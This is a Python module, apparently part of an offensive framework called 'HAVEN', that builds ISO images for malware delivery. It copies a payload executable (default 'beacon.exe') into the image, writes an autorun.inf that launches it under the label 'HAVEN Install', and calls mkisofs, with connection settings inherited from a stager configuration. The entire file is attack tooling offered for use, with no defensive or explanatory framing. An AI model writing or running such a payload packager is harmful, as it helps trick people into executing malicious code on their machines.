"""
ISO Generator — Generate ISO payloads
"""

import os
import subprocess
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class ISOConfig(StagerConfig):
    """ISO configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    payload_file: str = "beacon.exe"
    volume_label: str = "HAVEN"
    use_autorun: bool = True


class ISOGenerator:
    """
    Generate ISO payloads
    
    Methods:
    - ISO with payload
    - AutoRun configuration
    - Autorun.inf
    """
    
    def __init__(self, config: Optional[ISOConfig] = None):
        self.config = config or ISOConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[ISOConfig] = None) -> Tuple[str, str]:
        """
        Generate an ISO payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_iso()
    
    def _generate_iso(self) -> Tuple[str, str]:
        """Generate ISO payload"""
        # Create payload directory
        iso_dir = os.path.join(self.config.output_dir, "iso_content")
        os.makedirs(iso_dir, exist_ok=True)
        
        # Copy payload
        payload_src = os.path.join(self.config.output_dir, self.config.payload_file)
        payload_dst = os.path.join(iso_dir, self.config.payload_file)
        
        if os.path.exists(payload_src):
            import shutil
            shutil.copy2(payload_src, payload_dst)
        else:
            # Create placeholder
            with open(payload_dst, 'w') as f:
                f.write("HAVEN Payload")
        
        # Create autorun.inf
        if self.config.use_autorun:
            with open(os.path.join(iso_dir, "autorun.inf"), 'w') as f:
                f.write(f'''
[AutoRun]
open={self.config.payload_file}
icon={self.config.payload_file}
action=HAVEN Install
''')
        
        # Build ISO
        iso_path = os.path.join(self.config.output_dir, "stager.iso")
        cmd = [
            "mkisofs",
            "-J", "-R",
            "-V", self.config.volume_label,
            "-o", iso_path,
            iso_dir
        ]
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
        except:
            pass
        
        return "stager.iso", f"ISO created at {iso_path}"
